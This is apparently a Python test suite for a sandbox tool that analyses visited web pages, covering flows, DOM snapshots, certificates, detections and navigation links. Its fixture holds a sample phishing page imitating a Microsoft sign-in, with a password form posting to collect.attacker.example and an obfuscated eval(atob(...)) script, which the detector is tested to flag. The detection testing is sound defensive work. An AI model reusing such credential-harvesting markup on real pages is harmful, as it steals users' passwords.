"""Tests for the web-page analysis of a URL run (#4338 addendum 2): pages from
the gateway's flows and the browser's DOM snapshots, the DOM diff, detections,
certificate verdicts, statistics, technologies from a Wappalyzer-format set,
and the launcher's DevTools snapshot code. Real files, no mocks."""

import json
import sys
import tempfile
import unittest
from argparse import Namespace
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import webpage  # noqa: E402
import webtech  # noqa: E402
import winsbx  # noqa: E402

SERVED = b'<html><head><title>Sign in</title><meta name="generator" content="WordPress 6.4"></head><body><div id=app></div></body></html>'
RENDERED = (
    '<html><head><title>Microsoft account</title></head><body><div id="app"><form action="https://collect.attacker.example/p">'
    "<input type=\"password\"></form></div><script>eval(atob('YWxlcnQoMSk='))</script></body></html>"
)
NAV = [["sec-fetch-dest", "document"], ["sec-fetch-mode", "navigate"], ["sec-fetch-site", "none"]]


def flow(i, t, url, status=200, ctype="text/html", body=None, headers=None, system=False):
    return {
        "i": i,
        "ts_start": t,
        "ts_end": t + 0.1,
        "method": "GET",
        "url": url,
        "scheme": url.split(":")[0],
        "host": url.split("/")[2],
        "http_version": "HTTP/2.0",
        "pseudo_headers": [[":method", "GET"]],
        "request_headers": []
        if system
        else (headers or [["sec-fetch-dest", "script"], ["sec-fetch-site", "same-origin"]]),
        "status": status,
        "reason": "",
        "response_headers": [["server", "nginx/1.25.3"], ["content-type", ctype]],
        "content_type": ctype,
        "server_ip": "1.2.3.4",
        "server_port": 443,
        "sni": url.split("/")[2],
        "tls_version": "TLSv1.3",
        "alpn": "h2",
        "chain": "login.evil.example|aa" if i == 1 else "",
        "request_body": {"offset": None, "len": 0, "size": 0},
        "response_body": body or {"offset": None, "len": 0, "size": 0},
        "response_raw_size": 10,
        "error": "",
    }


def fixture(tmp: Path) -> Namespace:
    ext = tmp / "extract"
    ext.mkdir()
    (ext / "bodies.bin").write_bytes(SERVED)
    flows = [
        flow(0, 99.0, "https://www.bing.com/WS/Init", headers=NAV),
        flow(
            1,
            100.0,
            "https://login.evil.example/",
            body={"offset": 0, "len": len(SERVED), "size": len(SERVED)},
            headers=NAV,
        ),
        flow(2, 100.5, "https://login.evil.example/app.js", ctype="application/javascript"),
        flow(3, 101.0, "https://edge.microsoft.com/update", system=True),
        # The browser's new-tab page, fetched after the target: not one of its pages.
        flow(4, 102.0, "https://www.bing.com/WS/Init", headers=NAV),
        # A script's fetch of a binary is not a download.
        flow(5, 103.0, "https://login.evil.example/blob", ctype="application/octet-stream"),
    ]
    (ext / "mitm-extract.json").write_text(
        json.dumps(
            {
                "flows": flows,
                "body_bytes": len(SERVED),
                "certs": {
                    "aa": {
                        "sha256": "aa",
                        "cn": "login.evil.example",
                        "issuer": "CN=R11",
                        "sans": ["login.evil.example"],
                    }
                },
                "chains": {
                    "login.evil.example|aa": {
                        "server_name": "login.evil.example",
                        "chain": ["aa"],
                        "valid": False,
                        "error": "expired",
                    }
                },
            }
        )
    )
    dom = tmp / "browser" / "dom"
    dom.mkdir(parents=True)
    snap = {
        "url": "https://login.evil.example/",
        "title": "Microsoft account",
        "html": RENDERED,
        "counts": {"scripts": 1, "images": 0, "links": 0, "forms": 1, "iframes": 0},
        "forms": [{"action": "https://collect.attacker.example/p", "password": True}],
        "scripts": ["https://login.evil.example/app.js"],
    }
    (dom / "001-abcd.json").write_text(
        json.dumps(
            {
                "apiary": {"seq": 1, "t": 105.0, "target": "abcd"},
                "id": 3,
                "result": {"result": {"type": "string", "value": json.dumps(snap)}},
            }
        )
    )
    (dom / "002-bad.json").write_text("{not json")
    feed = tmp / "feed.jsonl"
    feed.write_text(
        json.dumps(
            {
                "k": "dns",
                "response": True,
                "qname": "login.evil.example",
                "answers": [{"type": "A", "value": "1.2.3.4"}],
                "t": 99.9,
            }
        )
        + "\n"
    )
    tech = tmp / "webtech" / "technologies"
    tech.mkdir(parents=True)
    (tech / "n.json").write_text(
        json.dumps(
            {
                "Nginx": {
                    "cats": [22],
                    "headers": {"Server": "nginx(?:/([\\d.]+))?\\;version:\\1"},
                },
                "Broken": {"html": "(unclosed"},
            }
        )
    )
    (tech / "w.json").write_text(
        json.dumps(
            {
                "WordPress": {
                    "cats": [1],
                    "meta": {"generator": "^WordPress ?([\\d.]+)?\\;version:\\1"},
                    "implies": "PHP",
                },
                "PHP": {"cats": [27]},
            }
        )
    )
    (tmp / "webtech" / "categories.json").write_text(
        json.dumps({"22": {"name": "Web servers"}, "1": {"name": "CMS"}})
    )
    frames = tmp / "frames.json"
    frames.write_text(json.dumps({"frames": [{"index": 0, "at": "2026-12-05T05:00:00Z"}]}))
    return Namespace(
        target="https://login.evil.example/",
        job="windows-x",
        extract=ext,
        browser_dir=tmp / "browser",
        browser_json=None,
        feed=feed,
        frames=frames,
        webtech=tmp / "webtech",
        geo=None,
    )


class WebPage(unittest.TestCase):
    def test_pages_start_at_the_target_and_carry_their_evidence(self):
        with tempfile.TemporaryDirectory() as tmp:
            data = webpage.build(fixture(Path(tmp)))
            self.assertEqual([p["url"] for p in data["pages"]], ["https://login.evil.example/"])
            page = data["pages"][0]
            self.assertEqual(page["title"], "Microsoft account")
            names = {d["name"] for d in page["detections"]}
            self.assertIn("Possible fake Microsoft sign-in page", names)
            self.assertIn("Credentials form posts to another domain", names)
            self.assertIn("Obfuscated script", names)
            self.assertIn("Invalid TLS certificate", names)
            self.assertEqual(page["verdict"], "malicious")
            self.assertEqual(page["tls"]["chain"][0]["cn"], "login.evil.example")
            self.assertEqual(page["url_parts"]["domain"], "evil.example")
            self.assertEqual(page["dns"][0], {"type": "A", "value": "1.2.3.4", "country": ""})
            self.assertGreater(page["dom"]["changes"], 0)
            self.assertIn('+<input type="password">', page["dom"]["diffs"][0]["diff"])
            self.assertEqual(
                page["stats"]["requests"], 3
            )  # the browser's own update check and new-tab page are not the page's
            self.assertNotIn("The page started a download", names)
            techs = {t["name"]: t for t in page["technologies"]}
            self.assertEqual(techs["Nginx"]["version"], "1.25.3")
            self.assertEqual(techs["WordPress"]["version"], "6.4")
            self.assertIn("PHP", techs)
            self.assertEqual(techs["Nginx"]["categories"], ["Web servers"])
            self.assertTrue(next(r for r in data["requests"] if r["i"] == 3)["system"])
            self.assertEqual(page["screenshots"][0]["index"], 0)

    def test_start_pages_are_dropped_when_the_target_was_not_intercepted(self):
        with tempfile.TemporaryDirectory() as tmp:
            ns = fixture(Path(tmp))
            ns.target = "https://elsewhere.example/"  # reached over HTTP/3: not in the flows
            data = webpage.build(ns)
            self.assertEqual([p["url"] for p in data["pages"]], ["https://login.evil.example/"])

    def test_main_writes_bounded_json(self):
        with tempfile.TemporaryDirectory() as tmp:
            ns = fixture(Path(tmp))
            out = Path(tmp) / "w.json"
            argv = [
                "--out",
                str(out),
                "--job",
                "windows-x",
                "--target",
                ns.target,
                "--extract",
                str(ns.extract),
                "--browser-dir",
                str(ns.browser_dir),
                "--feed",
                str(ns.feed),
            ]
            self.assertEqual(webpage.main(argv), 0)
            self.assertEqual(json.loads(out.read_text())["pages"][0]["id"], "1")
            with self.assertRaises(SystemExit):
                webpage.main(["--out", str(out), "--job", "../x", "--target", ns.target])

    def test_no_interception_says_what_is_missing(self):
        with tempfile.TemporaryDirectory():
            ns = Namespace(
                target="https://example.com/",
                job="j",
                extract=None,
                browser_dir=None,
                browser_json=None,
                feed=None,
                frames=None,
                webtech=None,
                geo=None,
            )
            data = webpage.build(ns)
            self.assertEqual(data["pages"][0]["url"], "https://example.com/")
            self.assertEqual(len(data["notes"]), 2)

    def test_registrable_domain(self):
        self.assertEqual(webpage.registrable("a.b.example.co.uk"), "example.co.uk")
        self.assertEqual(webpage.registrable("www.shop.example.rocks"), "example.rocks")
        self.assertEqual(webpage.registrable("1.2.3.4"), "1.2.3.4")


class Visits(unittest.TestCase):
    """#55 and #56: a page has the title, content and pictures of its own visit."""

    A, B = "https://shop.example/a", "https://shop.example/b"

    def report(self, navs=(), snaps=(), frames=(), embedded=()):
        """navs, embedded: (t, url[, status[, location[, referer]]]); snaps: (t, url, title[, tab[, trigger[, round]]])."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "dom").mkdir()
            flows = []
            for i, (t, url, *more) in enumerate([*navs, *embedded]):
                head = [*NAV[:2], ["sec-fetch-site", "same-origin" if i else "none"]]
                if i >= len(navs):
                    head[0] = ["sec-fetch-dest", "iframe"]
                if len(more) > 2:
                    head.append(["referer", more[2]])
                item = flow(i, t, url, status=more[0] if more else 200, headers=head)
                if len(more) > 1 and more[1]:
                    item["response_headers"].append(["location", more[1]])
                flows.append(item)
            (root / "mitm-extract.json").write_text(json.dumps({"flows": flows}))
            for seq, (t, url, title, *more) in enumerate(snaps, 1):
                page = {"url": url, "title": title, "html": f"<p>{title}</p>"}
                meta = {
                    "seq": more[2] if len(more) > 2 else seq,
                    "t": t,
                    "target": more[0] if more else "tab1",
                    "trigger": more[1] if len(more) > 1 else "timer",
                }
                (root / "dom" / f"{seq:03d}-x.json").write_text(
                    json.dumps({"apiary": meta, "result": {"result": {"value": json.dumps(page)}}})
                )
            (root / "frames.json").write_text(
                json.dumps(
                    {
                        "frames": [
                            {"index": i, "at": webpage.iso_at(t)} for i, t in enumerate(frames)
                        ]
                    }
                )
            )
            return webpage.build(
                Namespace(
                    target=self.A,
                    job="windows-x",
                    extract=root,
                    browser_dir=root,
                    browser_json=None,
                    feed=None,
                    frames=root / "frames.json",
                    webtech=None,
                    geo=None,
                )
            )

    def titles(self, data):
        return [(p["url"][-1], p["title"], p["dom"]["snapshot_count"]) for p in data["pages"]]

    def shots(self, data):
        return [[f["index"] for f in p["screenshots"]] for p in data["pages"]]

    def loose(self, data, what):
        key = "index" if what == "frames" else "seq"
        return [(x[key], x["reason"]) for x in data["unassigned"][what]]

    def test_two_paths_and_a_return_keep_their_own_content(self):
        data = self.report(
            navs=[(100, self.A), (120, self.B), (140, self.A)],
            snaps=[(105, self.A, "one"), (125, self.B, "two"), (145, self.A, "three")],
        )
        self.assertEqual(self.titles(data), [("a", "one", 1), ("b", "two", 1), ("a", "three", 1)])
        self.assertEqual([p["visit"]["number"] for p in data["pages"]], [1, 1, 2])
        self.assertEqual([p["dom"]["changes"] for p in data["pages"]], [0, 0, 0])
        self.assertEqual(data["unassigned"], {"snapshots": [], "frames": []})

    def test_a_return_from_the_cache_is_a_visit_without_a_request(self):
        data = self.report(
            navs=[(100, self.A), (120, self.B)],
            snaps=[(105, self.A, "one"), (125, self.B, "two"), (145, self.A, "three")],
        )
        self.assertEqual(self.titles(data), [("a", "one", 1), ("b", "two", 1), ("a", "three", 1)])
        self.assertEqual(data["pages"][2]["visit"]["source"], "snapshot")

    def test_a_reload_starts_a_new_visit_and_a_304_is_no_redirect(self):
        data = self.report(
            navs=[(100, self.A), (120, self.A, 304)],
            snaps=[(105, self.A, "one"), (110, self.A, "one"), (125, self.A, "two")],
        )
        self.assertEqual(self.titles(data), [("a", "one", 2), ("a", "two", 1)])
        self.assertEqual(data["pages"][0]["redirects"], [])
        data = self.report(
            navs=[(100, self.A, 302, self.B), (101, self.B)], snaps=[(105, self.B, "two")]
        )
        self.assertEqual(self.titles(data), [("b", "two", 1)])
        self.assertEqual(data["pages"][0]["redirects"], [self.A])

    def test_what_fits_several_visits_is_kept_once_at_the_run(self):
        # Two tabs open the same address at once; nothing says which is which.
        data = self.report(
            navs=[(100, self.A), (101, self.A)],
            snaps=[(105, self.A, "one", "tab1"), (106, self.A, "two", "tab2")],
        )
        self.assertEqual(self.titles(data), [("a", "", 0), ("a", "", 0)])
        self.assertEqual(
            self.loose(data, "snapshots"), [(1, "several-visits"), (2, "several-visits")]
        )
        self.assertIn("2 DOM snapshots", data["notes"][-1])
        # Without a time, a fourth snapshot of a page visited twice.
        data = self.report(
            navs=[(100, self.A), (120, self.B), (140, self.A)],
            snaps=[
                (105, self.A, "one"),
                (125, self.B, "two"),
                (145, self.A, "three"),
                (0, self.A, "when?"),
            ],
        )
        self.assertEqual([t for _, t, _ in self.titles(data)], ["one", "two", "three"])
        self.assertEqual(self.loose(data, "snapshots"), [(4, "several-visits")])
        self.assertEqual(data["unassigned"]["snapshots"][0]["title"], "when?")

    def test_the_tab_tells_interleaved_visits_apart(self):
        data = self.report(
            navs=[(100, self.A), (110, self.B), (130, self.A)],
            snaps=[
                (105, self.A, "one", "tab1"),
                (115, self.A, "one", "tab1"),
                (115.5, self.B, "two", "tab2"),
                (135, self.A, "three", "tab2"),
            ],
        )
        self.assertEqual(self.titles(data), [("a", "one", 2), ("b", "two", 1), ("a", "three", 1)])
        self.assertEqual([p["visit"]["tab"] for p in data["pages"]], ["tab1", "tab2", "tab2"])

    def test_a_snapshot_older_than_every_visit_is_not_guessed(self):
        data = self.report(navs=[(100, self.A)], snaps=[(40, self.A, "early")])
        self.assertEqual(self.titles(data), [("a", "", 0)])
        self.assertEqual(self.loose(data, "snapshots"), [(1, "before-visit")])
        # A clock that is a second behind is still the same visit.
        data = self.report(navs=[(100, self.A)], snaps=[(99, self.A, "one")])
        self.assertEqual(self.titles(data), [("a", "one", 1)])

    def test_a_frame_belongs_to_the_page_on_the_screen(self):
        other = "https://other.example/c"
        data = self.report(
            navs=[(100, self.A), (120, other), (120.5, self.B)],
            snaps=[
                (105, self.A, "one"),
                (125, self.B, "two"),
                (150, self.B, "two", "tab1", "close"),
            ],
            # before any page, page a, the change, page b, after the browser closed
            frames=[90, 110, 120, 130, 160],
        )
        self.assertEqual([p["url"] for p in data["pages"]], [self.A, other, self.B])
        self.assertEqual(self.shots(data), [[1], [], [3]])
        self.assertEqual(data["pages"][1]["screenshot_count"], 0)
        self.assertEqual(
            self.loose(data, "frames"),
            [(0, "before-first-page"), (2, "page-change"), (4, "browser-closed")],
        )

    def test_two_hosts_with_one_frame_each(self):
        other = "https://other.example/c"
        data = self.report(navs=[(100, self.A), (120, other)], frames=[110, 130, 50])
        self.assertEqual(self.shots(data), [[0], [1]])
        self.assertEqual(self.loose(data, "frames"), [(2, "before-first-page")])

    def test_a_late_page_keeps_its_frame_after_more_than_sixty(self):
        data = self.report(navs=[(100, self.A), (300, self.B)], frames=[*range(110, 180), 310])
        self.assertEqual(len(data["pages"][0]["screenshots"]), 60)
        self.assertEqual(data["pages"][0]["screenshot_count"], 70)
        self.assertEqual(self.shots(data)[1], [70])

    def test_no_frame_is_assigned_while_two_tabs_may_be_open(self):
        data = self.report(
            navs=[(100, self.A), (120, self.B)],
            snaps=[
                (105, self.A, "one", "tab1"),
                (112, self.A, "one", "tab1"),
                # One round reads both tabs; the next finds only the second.
                (125, self.B, "two", "tab2", "timer", 3),
                (126, self.A, "one", "tab1", "timer", 3),
                (145, self.B, "two", "tab2", "timer", 4),
            ],
            frames=[108, 130, 150],
        )
        self.assertEqual(self.shots(data), [[0], [2]])
        self.assertEqual(self.loose(data, "frames"), [(1, "several-tabs")])

    def test_a_page_that_reloads_itself_hides_no_other_page(self):
        navs = [(100 + i, self.A) for i in range(20)] + [(200, self.B)]
        data = self.report(navs=navs, snaps=[(118.5, self.A, "one"), (205, self.B, "two")])
        self.assertEqual(len(data["pages"]), webpage.MAX_PAGES)
        self.assertEqual(self.titles(data)[-1], ("b", "two", 1))
        self.assertEqual(self.loose(data, "snapshots"), [(1, "page-limit")])
        self.assertIn("Visits beyond the limit of 12 pages: 9.", data["notes"])


class PageLinks(unittest.TestCase):
    """APIARY#4713: a link needs proof; without it the reason stands."""

    A, B = Visits.A, Visits.B
    OTHER = "https://other.example/c"

    def links(self, **run):
        """(kind, last letter of the address, parent's place or its missing reason, relation)"""
        graph = Visits.report(self, **run)["navigation"]
        place = {e["id"]: n for n, e in enumerate(graph["entries"])}
        return [
            (e["kind"], e["url"][-1], place[e["from"]] if e["from"] else e["reason"], e["relation"])
            for e in graph["entries"]
        ]

    def test_visits_a_frame_a_redirect_and_a_304(self):
        # A twice and once in a frame, a 302 to B, and a 304 that leads nowhere.
        got = self.links(
            navs=[
                (100, self.A),
                (120, self.A + "go", 302, self.B, self.A),
                (120.2, self.B, 200, "", self.A),
                (140, self.A, 304, "", self.B),
            ],
            embedded=[(122, self.A, 200, "", self.B)],
        )
        self.assertEqual(
            got,
            [
                ("page", "a", "browser-started", ""),
                ("redirect", "o", 0, "link"),
                ("page", "b", 1, "redirect"),
                ("frame", "a", 2, "frame"),
                ("page", "a", 2, "link"),
            ],
        )

    def test_time_alone_links_nothing(self):
        got = self.links(navs=[(100, self.A), (101, self.B)])
        self.assertEqual(got[1], ("page", "b", "no-referrer", ""))
        # The target of a redirect, asked for a minute later, is another visit.
        got = self.links(navs=[(100, self.A), (110, self.A + "x", 302, self.B), (170, self.B)])
        self.assertEqual(got[2], ("page", "b", "no-referrer", ""))

    def test_a_page_opened_twice_is_not_guessed(self):
        got = self.links(navs=[(100, self.A), (110, self.A), (120, self.B, 200, "", self.A)])
        self.assertEqual(got[2][2], "several-parents")
        two = [(100, self.A), (110, self.A + "x", 302, self.B), (110.1, self.A + "y", 302, self.B)]
        self.assertEqual(self.links(navs=[*two, (110.3, self.B)])[3][2], "several-parents")

    def test_a_circle_is_a_longer_path(self):
        got = self.links(
            navs=[(100, self.A), (110, self.B, 200, "", self.A), (120, self.A, 200, "", self.B)]
        )
        self.assertEqual([x[2] for x in got], ["browser-started", 0, 1])
        # A redirect to itself: each request follows the one before it.
        got = self.links(
            navs=[(100, self.A, 302, self.A), (100.2, self.A, 302, self.A), (100.4, self.A)]
        )
        self.assertEqual([x[2] for x in got], ["browser-started", 0, 1])

    def test_another_site_names_only_its_origin(self):
        run = {"navs": [(100, self.A), (110, self.OTHER, 200, "", "https://shop.example/")]}
        entry = Visits.report(self, **run)["navigation"]["entries"][1]
        self.assertEqual((entry["from"], entry["confidence"]), ("n1", "likely"))
        run["navs"].insert(1, (105, self.B, 200, "", self.A))
        entry = Visits.report(self, **run)["navigation"]["entries"][2]
        self.assertEqual((entry["from"], entry["reason"]), (None, "several-parents"))
        got = self.links(navs=[(100, self.A), (110, self.B, 200, "", "https://shop.example/gone")])
        self.assertEqual(got[1][2], "parent-not-recorded")

    def test_an_address_no_parser_reads_ends_the_chain_and_keeps_the_report(self):
        for bad in ("http://[", "//[::1"):
            with self.subTest(bad=bad):
                # As the target's own redirect, as a later one, and as the page before.
                data = Visits.report(self, navs=[(100, self.A, 302, bad), (101, self.B)])
                self.assertEqual(data["navigation"]["entries"][0]["url"], self.A)
                run = {"navs": [(100, self.A), (110, self.A + "x", 302, bad), (110.2, self.B)]}
                self.assertEqual([x[0] for x in self.links(**run)], ["page", "redirect", "page"])
                got = self.links(navs=[(100, self.A), (110, self.B, 200, "", bad)])
                self.assertEqual(got[1][2], "parent-not-recorded")

    def test_tabs_a_missing_answer_and_a_page_without_a_request(self):
        data = Visits.report(
            self,
            navs=[(100, self.A), (110, self.B, 200, "", self.A), (130, self.OTHER, 0, "", self.B)],
            snaps=[
                (105, self.A, "one", "tab1"),
                (112, self.A, "one", "tab1"),
                (112.5, self.B, "two", "tab2"),
                (150, self.A + "cached", "three", "tab1"),
            ],
        )
        entries = data["navigation"]["entries"]
        self.assertEqual([e["relation"] for e in entries], ["", "new-tab", "link", ""])
        self.assertEqual((entries[2]["status"], entries[3]["reason"]), (0, "no-request"))
        self.assertEqual([e["page"] for e in entries], ["1", "2", "3", "4"])

    def test_the_limit_keeps_the_pages_and_says_what_is_missing(self):
        frames = [(101 + n / 100, self.A + f"f{n}", 200, "", self.A) for n in range(400)]
        late = (300, self.B, 200, "", self.A + "f399")
        graph = Visits.report(self, navs=[(100, self.A), late], embedded=frames)["navigation"]
        self.assertEqual((len(graph["entries"]), graph["omitted"]), (webpage.MAX_NAVIGATION, 102))
        self.assertEqual(
            (graph["entries"][-1]["page"], graph["entries"][-1]["reason"]), ("2", "limit")
        )


class Fingerprints(unittest.TestCase):
    def test_patterns(self):
        regex, version, confidence = webtech.parse_pattern(
            "jquery-([\\d.]+)\\.js\\;version:\\1\\;confidence:50"
        )
        self.assertEqual((version, confidence), ("\\1", 50))
        self.assertIsNone(webtech.parse_pattern("(unclosed"))
        self.assertEqual(
            webtech.meta_tags('<meta name="Generator" content="Hugo 0.1">'),
            {"generator": "Hugo 0.1"},
        )
        self.assertEqual(webtech.script_sources('<script async src="/a.js"></script>'), ["/a.js"])


class SysmonReplay(unittest.TestCase):
    def test_processes_and_files_become_timed_events(self):
        events = winsbx.sysmon_events(
            [
                {
                    "pid": 8136,
                    "ppid": 1560,
                    "image": "C:\\Windows\\System32\\powershell.exe",
                    "command_line": "powershell -File x.ps1",
                    "started_at": "2026-12-04T20:30:31.8810783Z",
                },
                {"pid": "bad"},
                {"pid": 1, "image": "x.exe", "started_at": "not a time"},
            ],
            [
                {
                    "path": "C:\\Users\\u\\Downloads\\a.ps1",
                    "process": "powershell.exe",
                    "at": "2026-12-04T20:30:04.1085203Z",
                    "op": "create",
                },
                {"op": "create"},
            ],
        )
        self.assertEqual([e["k"] for e in events], ["proc", "file"])
        self.assertEqual(events[0]["name"], "powershell.exe")
        self.assertAlmostEqual(events[0]["t"], 1796416231.881, places=2)
        self.assertEqual(events[1]["op"], "create")


class Launcher(unittest.TestCase):
    def test_chromium_runs_take_dom_snapshots_over_a_local_devtools_port(self):
        script = winsbx.url_launcher("https://example.com/", "edge", "open", 290)
        self.assertIn("--remote-debugging-port=$cdpPort", script)
        self.assertIn("Page.createIsolatedWorld", script)
        self.assertIn("http://127.0.0.1:$cdpPort/json/list", script)
        self.assertEqual(script.count("DomSnapshot $snapSeq"), 2)
        firefox = winsbx.url_launcher("https://example.com/", "firefox", "open", 290)
        self.assertNotIn("DomSnapshot", firefox)


class SnapshotTimelineTests(unittest.TestCase):
    """dash#612 item 26: each DOM snapshot with its time, trigger and screenshot."""

    def snap(self, seq, t, trigger="timer", shot="", html="<html></html>"):
        return {
            "seq": seq,
            "t": t,
            "trigger": trigger,
            "shot": shot,
            "target": "abcd",
            "url": "https://a.example/",
            "title": "A",
            "html": html,
        }

    def test_the_launchers_screenshot_wins_then_the_nearest_frame_then_none(self):
        frames = [
            {"index": 0, "at": "1970-01-01T00:01:40Z"},
            {"index": 3, "at": "1970-01-01T00:02:10Z"},
        ]
        timeline = webpage.snapshot_timeline(
            [
                self.snap(1, 101.0, "navigation", "001-abcd.jpg"),
                self.snap(2, 128.0),
                self.snap(3, 400.0, "close"),
            ],
            "windows-x",
            frames,
        )
        self.assertEqual(timeline[0]["screenshot_file"], "windows-x.dom-001-abcd.jpg")
        self.assertEqual(timeline[0]["trigger"], "navigation")
        self.assertEqual(timeline[0]["at"], "1970-01-01T00:01:41Z")
        self.assertEqual(timeline[1]["screenshot_file"], "windows-x.shot-03.png")
        self.assertIsNone(timeline[2]["screenshot_file"])

    def test_a_frame_is_never_borrowed_across_a_navigation(self):
        frames = [
            {"index": 1, "at": "1970-01-01T00:01:45Z"},
            {"index": 2, "at": "1970-01-01T00:01:35Z"},
        ]
        timeline = webpage.snapshot_timeline(
            [self.snap(1, 100.0), self.snap(2, 104.0, "navigation"), self.snap(3, 110.0)],
            "j",
            frames,
        )
        # 1 (t=100) may not take frame 1 (t=105): page 2 had already loaded.
        self.assertEqual(
            [e["screenshot_file"] for e in timeline],
            ["j.shot-02.png", "j.shot-01.png", "j.shot-01.png"],
        )

    def test_the_html_is_bounded_and_says_so(self):
        big = "x" * (webpage.MAX_TIMELINE_HTML + 5)
        entry = webpage.snapshot_timeline([self.snap(1, 1.0, html=big)], "j", [])[0]
        self.assertEqual(len(entry["html"]), webpage.MAX_TIMELINE_HTML)
        self.assertTrue(entry["html_truncated"])
        self.assertEqual(entry["html_size"], len(big))

    def test_a_snapshot_file_carries_its_trigger_and_screenshot(self):
        with tempfile.TemporaryDirectory() as tmp:
            dom = Path(tmp) / "dom"
            dom.mkdir()
            value = json.dumps({"url": "https://a.example/", "title": "A", "html": "<p>"})
            answer = {"result": {"result": {"value": value}}}
            (dom / "001-abcd.json").write_text(
                json.dumps(
                    {
                        "apiary": {"seq": 1, "t": 5.0, "target": "abcd", "trigger": "navigation"},
                        **answer,
                    }
                )
            )
            (dom / "001-abcd.jpg").write_bytes(b"\xff\xd8\xff\xe0")
            (dom / "002-abcd.json").write_text(
                json.dumps(
                    {"apiary": {"seq": 2, "t": 9.0, "target": "abcd", "trigger": "bogus"}, **answer}
                )
            )
            snaps = webpage.dom_snapshots(Path(tmp))
            self.assertEqual(
                [(s["trigger"], s["shot"]) for s in snaps],
                [("navigation", "001-abcd.jpg"), ("timer", "")],
            )

    def test_only_the_launchers_jpegs_are_exported(self):
        with tempfile.TemporaryDirectory() as tmp:
            dom, results = Path(tmp) / "dom", Path(tmp) / "results"
            dom.mkdir()
            results.mkdir()
            (dom / "001-abcd.jpg").write_bytes(b"\xff\xd8\xff\xe0rest")
            (dom / "002-abcd.jpg").write_bytes(b"<html>not a jpeg")
            (dom / "evil name.jpg").write_bytes(b"\xff\xd8\xff")
            (dom / "003-abcd.jpg").symlink_to(dom / "001-abcd.jpg")
            self.assertEqual(winsbx.export_dom_shots(dom, results, "windows-x"), 1)
            self.assertEqual([p.name for p in results.iterdir()], ["windows-x.dom-001-abcd.jpg"])

    def test_the_launcher_snapshots_on_navigation_with_a_screenshot(self):
        script = winsbx.url_launcher("https://example.com/", "edge", "open", 290)
        self.assertIn("Page.captureScreenshot", script)
        self.assertIn("function NavWatch", script)
        self.assertIn("DomSnapshot $script:snapSeq 'navigation'", script)
        self.assertIn("DomSnapshot $snapSeq 'timer'", script)
        self.assertIn("DomSnapshot $snapSeq 'close'", script)
        self.assertIn('"trigger":"\' + $trigger', script)


if __name__ == "__main__":
    unittest.main()
